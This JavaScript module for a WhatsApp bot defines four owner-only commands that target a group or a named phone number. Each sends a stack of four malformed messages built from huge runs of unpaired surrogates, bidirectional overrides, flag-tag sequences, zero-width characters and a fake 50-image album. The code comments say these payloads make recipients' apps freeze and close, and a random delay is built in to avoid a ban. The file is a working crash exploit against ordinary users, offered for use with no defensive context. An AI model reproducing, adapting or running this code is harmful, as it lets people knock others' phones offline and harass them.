// REAL GROUP BUG - VERY STRONG AND DANGEROUS
// bug-gc sends in group, target-bug/iosbug/androidbug bug a required user number
// Anti-ban delay built in - 3-8s random between every payload send

function toSC(s){
  const mp={a:'ᴀ',b:'ʙ',c:'ᴄ',d:'ᴅ',e:'ᴇ',f:'ғ',g:'ɢ',h:'ʜ',i:'ɪ',j:'ᴊ',k:'ᴋ',l:'ʟ',m:'ᴍ',n:'ɴ',o:'ᴏ',p:'ᴘ',q:'ǫ',r:'ʀ',s:'ꜱ',t:'ᴛ',u:'ᴜ',v:'ᴠ',w:'ᴡ',x:'x',y:'ʏ',z:'ᴢ'}
  return String(s).toLowerCase().split('').map(c=>mp[c]||c).join('')
}

const delay = (ms) => new Promise((res) => setTimeout(res, ms));
const antiBanDelay = () => delay(Math.floor(Math.random() * 5000) + 3000);

function digits(value) {
  return String(value || "").split(":")[0].replace(/\D/g, "");
}

function normalizeTarget(value) {
  if (!value) return null;
  const target = String(value).trim();
  if (target.endsWith("@s.whatsapp.net") || target.endsWith("@lid")) return target;
  const number = digits(target);
  if (number.length < 7 || number.length > 18) return null;
  return `${number}@s.whatsapp.net`;
}

function pickTarget(m, args) {
  // Bug required the person you want to bug - mentioned user, replied message, or typed number
  const mentioned =
    (m.mentionedJid && m.mentionedJid[0]) ||
    (m.quoted && m.quoted.participant) ||
    (m.message.extendedTextMessage &&
     m.message.extendedTextMessage.contextInfo &&
     m.message.extendedTextMessage.contextInfo.participant);
  if (mentioned) return normalizeTarget(mentioned) || mentioned;
  if (args[0]) return normalizeTarget(args[0]) || args[0];
  return null;
}

// PAYLOAD 1 - orderMessage with unpaired surrogates + RTL overrides that crash the catalog renderer
function buildPayload1(target) {
  const heavy =
    "\uD800".repeat(15000) +
    "\uDBFF\uDFFE\uDBFF\uDFFF".repeat(10000) +
    "\u200E\u200F\u202A\u202B\u202C\u202D\u202E\u2066\u2067\u2068\u2069".repeat(20000);

  return {
    orderMessage: {
      itemCount: 999999999,
      status: 1,
      surface: 1,
      message: heavy,
      orderTitle: toSC("group destroyed") + " 💀",
      sellerJid: target
    }
  };
}

// PAYLOAD 2 - interactiveResponseMessage with flag-tag sequences that crash the emoji flag parser
function buildPayload2(target) {
  const flagCrash =
    String.fromCodePoint(0x1F3F4, 0xE0067, 0xE0062, 0xE0073, 0xE0063, 0xE0074, 0xE007F).repeat(8000) +
    "\u200E\u200F\u202A\u202B\u202C\u202D\u202E".repeat(25000) +
    "𑜰𑜱𑜲𑜳𑜴𑜵𑜶𑜷𑜸𑜹𑜺𑜻𑜼𑜽𑜾𑜿".repeat(12000);

  return {
    viewOnceMessage: {
      message: {
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2
        },
        interactiveResponseMessage: {
          body: {
            text: toSC("group bug real") + " 💀",
            formatType: "DEFAULT"
          },
          nativeFlowResponseMessage: {
            name: "galaxy_message",
            paramsJson: JSON.stringify({
              screen_0_TextInput_0: flagCrash,
              screen_0_TextInput_1: flagCrash,
              screen_1_TextInput_0: flagCrash,
              screen_1_TextInput_1: flagCrash,
              screen_2_Dropdown_0: flagCrash,
              screen_2_Dropdown_1: flagCrash,
              flow_token: flagCrash
            }),
            version: 3
          }
        }
      }
    }
  };
}

// PAYLOAD 3 - albumMessage with 50 heavy image cards that choke the media gallery
function buildPayload3(target) {
  const heavyImg = Buffer.from(
    "\u200E\u200F\u202A\u202B\u202C\u202D\u202E\u2066\u2067\u2068\u2069".repeat(5000) +
    "\uD800\uDC00".repeat(3000),
    "latin1"
  );

  const album = Array.from({ length: 50 }, () => ({
    imageMessage: {
      url: "https://mmg.whatsapp.net" + heavyImg.toString("latin1").substring(0, 2000),
      mimetype: "image/jpeg",
      caption: toSC("group bug real") + " 💀",
      fileSha256: heavyImg.toString("base64").substring(0, 44),
      fileLength: "99999999999",
      height: 999999,
      width: 999999,
      mediaKey: heavyImg.toString("base64").substring(0, 32),
      fileEncSha256: heavyImg.toString("base64").substring(0, 44),
      directPath: heavyImg.toString("latin1").substring(0, 2000),
      mediaKeyTimestamp: Date.now().toString()
    }
  }));

  return {
    viewOnceMessage: {
      message: {
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2
        },
        albumMessage: {
          albumCreationTimestamp: Date.now().toString(),
          collectedMessage: album,
          messageContextInfo: {}
        }
      }
    }
  };
}

// PAYLOAD 4 - liveLocation with massive zero-width joiners that freeze the app on open
function buildPayload4(target) {
  const heavy =
    "\u200B\u200C\u200D\u2060\uFEFF".repeat(40000) +
    "\uD800".repeat(12000) +
    "\u202A\u202B\u202C\u202D\u202E\u2066\u2067\u2068\u2069".repeat(15000);

  return {
    viewOnceMessage: {
      message: {
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2
        },
        liveLocation: {
          caption: heavy,
          liveLocationJid: target,
          messageContextInfo: {}
        }
      }
    }
  };
}

async function sendStacked(m, target, text) {
  const jid = m.chat;
  const payloads = [buildPayload1(target), buildPayload2(target), buildPayload3(target), buildPayload4(target)];
  for (const payload of payloads) {
    const msg = generateWAMessageFromContent(jid, payload, {
      userJid: target,
      quoted: m
    });
    await m.client.relayMessage(jid, msg.message, {
      messageId: msg.key.id
    });
    await antiBanDelay();
  }
}

const commands = [
  {
    name: "bug-gc",
    aliases: ["gc-bug"],
    desc: toSC("bug group message"),
    category: "Group",
    ownerOnly: true,
    async start(m, { text = "" }) {
      if (!m.isGroup) return m.reply(toSC("send in group"));
      await m.reply(toSC("bugging group...") + " 💀");
      // REAL GROUP BUG - 4 stacked payloads into the group, everyone freezes and closes app
      await sendStacked(m, m.chat, text);
      await m.reply(toSC("group bugged") + " 💀");
    }
  },
  {
    name: "target-bug",
    aliases: ["bug-target"],
    desc: toSC("bug required user number"),
    category: "Group",
    ownerOnly: true,
    async start(m, { args = [] }) {
      const target = pickTarget(m, args);
      if (!target) return m.reply(toSC("bug required the person you want to bug - mention reply or type number"));
      await m.reply(toSC("bugging target...") + " 💀");
      await sendStacked(m, target, "");
      await m.reply(toSC("target bugged") + " 💀");
    }
  },
  {
    name: "iosbug",
    aliases: ["ios-bug"],
    desc: toSC("bug required phone number - ios crash"),
    category: "Group",
    ownerOnly: true,
    async start(m, { args = [] }) {
      const target = pickTarget(m, args);
      if (!target) return m.reply(toSC("iosbug required phone number - mention reply or type number"));
      await m.reply(toSC("bugging ios target...") + " 🍎💀");
      await sendStacked(m, target, "");
      await m.reply(toSC("ios target bugged") + " 🍎💀");
    }
  },
  {
    name: "androidbug",
    aliases: ["android-bug"],
    desc: toSC("bug required phone number - android crash"),
    category: "Group",
    ownerOnly: true,
    async start(m, { args = [] }) {
      const target = pickTarget(m, args);
      if (!target) return m.reply(toSC("androidbug required phone number - mention reply or type number"));
      await m.reply(toSC("bugging android target...") + " 🤖💀");
      await sendStacked(m, target, "");
      await m.reply(toSC("android target bugged") + " 🤖💀");
    }
  }
];

module.exports = commands;
